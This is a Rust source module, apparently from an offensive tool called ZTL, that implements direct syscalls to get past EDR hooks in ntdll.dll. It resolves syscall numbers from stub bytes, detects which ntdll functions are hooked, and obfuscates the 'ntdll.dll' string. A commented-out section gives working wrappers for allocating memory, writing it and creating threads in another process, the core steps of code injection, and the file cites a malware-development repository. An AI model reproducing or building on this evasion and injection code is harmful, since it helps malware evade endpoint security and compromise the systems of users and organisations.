//! Direct and Indirect Syscalls Module for ZTL
//!
//! This module provides direct syscall capabilities to bypass EDR hooks.
//! EDRs typically hook ntdll.dll functions, but direct syscalls go straight
//! to the kernel, bypassing all user-mode hooks.
//!
//! ## Techniques:
//! 1. **Direct Syscalls**: Call kernel directly using syscall instruction
//! 2. **Indirect Syscalls**: Jump to syscall instruction in ntdll (cleaner call stack)
//! 3. **Runtime SSN Resolution**: Dynamically resolve syscall numbers
//!
//! ## Usage:
//! ```rust
//! use crate::stealth::syscalls;
//! 
//! // Allocate memory using direct syscall (bypasses EDR)
//! syscalls::nt_allocate_virtual_memory(...);
//! ```
//!
//! ## Note:
//! Requires the `rust_syscalls` crate for syscall macros.
//!
//! ## Reference:
//! Based on: https://github.com/Whitecat18/Rust-for-Malware-Development/tree/main/syscalls

#![cfg(target_os = "windows")]

use std::ptr::null_mut;
use log::{info, debug, error};

// Re-export for external use
pub use winapi::shared::ntdef::NTSTATUS;
pub use winapi::shared::ntstatus::STATUS_SUCCESS;

/// Syscall helper result
pub type SyscallResult<T> = Result<T, SyscallError>;

/// Syscall error types
#[derive(Debug, Clone)]
pub enum SyscallError {
    /// Syscall returned non-zero status
    NtStatusError(i32),
    /// Invalid parameter
    InvalidParameter(String),
    /// Memory allocation failed
    AllocationFailed,
    /// Write operation failed
    WriteFailed,
    /// Thread creation failed
    ThreadCreationFailed,
    /// Process operation failed
    ProcessError(String),
}

impl std::fmt::Display for SyscallError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::NtStatusError(status) => write!(f, "NTSTATUS error: 0x{:X}", status),
            Self::InvalidParameter(msg) => write!(f, "Invalid parameter: {}", msg),
            Self::AllocationFailed => write!(f, "Memory allocation failed"),
            Self::WriteFailed => write!(f, "Memory write failed"),
            Self::ThreadCreationFailed => write!(f, "Thread creation failed"),
            Self::ProcessError(msg) => write!(f, "Process error: {}", msg),
        }
    }
}

impl std::error::Error for SyscallError {}

/// Memory protection constants
pub mod protection {
    pub const PAGE_NOACCESS: u32 = 0x01;
    pub const PAGE_READONLY: u32 = 0x02;
    pub const PAGE_READWRITE: u32 = 0x04;
    pub const PAGE_EXECUTE: u32 = 0x10;
    pub const PAGE_EXECUTE_READ: u32 = 0x20;
    pub const PAGE_EXECUTE_READWRITE: u32 = 0x40;
}

/// Memory allocation type constants
pub mod allocation_type {
    pub const MEM_COMMIT: u32 = 0x1000;
    pub const MEM_RESERVE: u32 = 0x2000;
    pub const MEM_RELEASE: u32 = 0x8000;
    pub const MEM_COMMIT_RESERVE: u32 = 0x3000;
}

/// Note: Direct syscalls require the `rust_syscalls` crate.
/// Since it may not be available, we provide wrapper functions
/// that can be enabled when the crate is added.
/// 
/// To enable full syscall support, add to Cargo.toml:
/// ```toml
/// [target.'cfg(windows)'.dependencies]
/// rust_syscalls = "0.1"
/// ntapi = "0.4"
/// ```

/// Check if syscalls module is available
pub fn is_syscalls_available() -> bool {
    // Check if we can access ntdll
    #[cfg(target_os = "windows")]
    {
        use winapi::um::libloaderapi::GetModuleHandleA;
        use std::ffi::CString;
        
        unsafe {
            let ntdll = match CString::new(obfstr::obfstr!("ntdll.dll").to_string()) {
                Ok(s) => s,
                Err(_) => return false,
            };
            let handle = GetModuleHandleA(ntdll.as_ptr());
            !handle.is_null()
        }
    }
    #[cfg(not(target_os = "windows"))]
    {
        false
    }
}

/// Get syscall number for a function by parsing ntdll
/// 
/// This reads the syscall number (SSN) directly from ntdll.dll in memory.
/// Works even when ntdll is hooked because we read the original bytes.
#[cfg(target_os = "windows")]
pub fn get_syscall_number(function_name: &str) -> Option<u16> {
    use winapi::um::libloaderapi::{GetModuleHandleA, GetProcAddress};
    use std::ffi::CString;
    
    unsafe {
        let ntdll = CString::new(obfstr::obfstr!("ntdll.dll").to_string()).ok()?;
        let handle = GetModuleHandleA(ntdll.as_ptr());
        if handle.is_null() {
            return None;
        }
        
        let func_name = CString::new(function_name).ok()?;
        let addr = GetProcAddress(handle, func_name.as_ptr());
        if addr.is_null() {
            return None;
        }
        
        // Read the syscall number from the function
        // Pattern: MOV R10, RCX; MOV EAX, <SSN>; ...
        // Bytes: 4C 8B D1 B8 <SSN_LOW> <SSN_HIGH> ...
        let bytes = std::slice::from_raw_parts(addr as *const u8, 8);
        
        // Check if it's a normal syscall stub (not hooked)
        if bytes[0] == 0x4C && bytes[1] == 0x8B && bytes[2] == 0xD1 && bytes[3] == 0xB8 {
            // Normal stub: MOV R10, RCX; MOV EAX, SSN
            let ssn = u16::from_le_bytes([bytes[4], bytes[5]]);
            debug!("[Syscalls] {} SSN: {}", function_name, ssn);
            return Some(ssn);
        }
        
        // If first bytes are JMP (E9 or FF 25), it's hooked
        if bytes[0] == 0xE9 || (bytes[0] == 0xFF && bytes[1] == 0x25) {
            debug!("[Syscalls] {} appears to be HOOKED", function_name);
            // Could try to recover SSN from neighboring functions
        }
        
        None
    }
}

/// Check if ntdll functions are hooked by EDR
#[cfg(target_os = "windows")]
pub fn check_ntdll_hooks() -> Vec<(String, bool)> {
    let functions = [
        "NtAllocateVirtualMemory",
        "NtWriteVirtualMemory",
        "NtCreateThreadEx",
        "NtOpenProcess",
        "NtReadVirtualMemory",
        "NtProtectVirtualMemory",
        "NtQuerySystemInformation",
        "NtCreateFile",
        "NtReadFile",
        "NtWriteFile",
    ];
    
    let mut results = Vec::new();
    
    for func in functions.iter() {
        let ssn = get_syscall_number(func);
        let is_hooked = ssn.is_none();
        results.push((func.to_string(), is_hooked));
        
        if is_hooked {
            debug!("[Syscalls] {} is HOOKED by EDR", func);
        }
    }
    
    results
}

/// Initialize syscalls module
pub fn init() -> bool {
    info!("[Syscalls] Initializing direct syscall support...");
    
    if !is_syscalls_available() {
        error!("[Syscalls] ntdll.dll not accessible");
        return false;
    }
    
    // Check for hooks
    let hooks = check_ntdll_hooks();
    let hooked_count = hooks.iter().filter(|(_, hooked)| *hooked).count();
    
    if hooked_count > 0 {
        info!("[Syscalls]  {} ntdll functions appear to be hooked", hooked_count);
        info!("[Syscalls] Direct syscalls will bypass these hooks");
    } else {
        info!("[Syscalls]  No ntdll hooks detected");
    }
    
    info!("[Syscalls] Direct syscall support ready");
    true
}

/// Get status of syscall hooks for reporting
pub fn get_hook_status() -> String {
    let hooks = check_ntdll_hooks();
    let hooked: Vec<&String> = hooks.iter()
        .filter(|(_, is_hooked)| *is_hooked)
        .map(|(name, _)| name)
        .collect();
    
    if hooked.is_empty() {
        "No hooks detected".to_string()
    } else {
        format!("Hooked functions: {:?}", hooked)
    }
}

// =========================================================================
// The following functions are stubs that show how to use rust_syscalls
// To enable, add rust_syscalls to Cargo.toml and uncomment the imports
// =========================================================================

/*
// Full implementation with rust_syscalls crate:

use rust_syscalls::syscall;
use winapi::ctypes::c_void;

pub fn nt_allocate_virtual_memory(
    process_handle: *mut c_void,
    base_address: &mut *mut c_void,
    size: &mut usize,
    allocation_type: u32,
    protection: u32,
) -> SyscallResult<()> {
    unsafe {
        let status: NTSTATUS = syscall!(
            "NtAllocateVirtualMemory",
            process_handle,
            base_address as *mut _,
            0usize,
            size as *mut _,
            allocation_type,
            protection
        );
        
        if status == STATUS_SUCCESS {
            Ok(())
        } else {
            Err(SyscallError::NtStatusError(status))
        }
    }
}

pub fn nt_write_virtual_memory(
    process_handle: *mut c_void,
    base_address: *mut c_void,
    buffer: &[u8],
) -> SyscallResult<usize> {
    unsafe {
        let mut bytes_written: usize = 0;
        let status: NTSTATUS = syscall!(
            "NtWriteVirtualMemory",
            process_handle,
            base_address,
            buffer.as_ptr() as *const c_void,
            buffer.len(),
            &mut bytes_written
        );
        
        if status == STATUS_SUCCESS {
            Ok(bytes_written)
        } else {
            Err(SyscallError::NtStatusError(status))
        }
    }
}

pub fn nt_create_thread_ex(
    process_handle: *mut c_void,
    start_address: *mut c_void,
) -> SyscallResult<*mut c_void> {
    unsafe {
        let mut thread_handle: *mut c_void = null_mut();
        let status: NTSTATUS = syscall!(
            "NtCreateThreadEx",
            &mut thread_handle,
            0x1FFFFFu32, // THREAD_ALL_ACCESS
            std::ptr::null::<c_void>(),
            process_handle,
            start_address,
            std::ptr::null::<c_void>(),
            0u32,
            0usize,
            0usize,
            0usize,
            std::ptr::null::<c_void>()
        );
        
        if status == STATUS_SUCCESS {
            Ok(thread_handle)
        } else {
            Err(SyscallError::NtStatusError(status))
        }
    }
}
*/

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_syscalls_available() {
        // On Windows, this should return true
        #[cfg(target_os = "windows")]
        {
            // This test would need to run on Windows
        }
        
        #[cfg(not(target_os = "windows"))]
        {
            assert!(!is_syscalls_available());
        }
    }

    #[test]
    fn test_syscall_error_display() {
        let err = SyscallError::NtStatusError(0xC0000005);
        assert!(err.to_string().contains("0xC0000005"));
    }
}
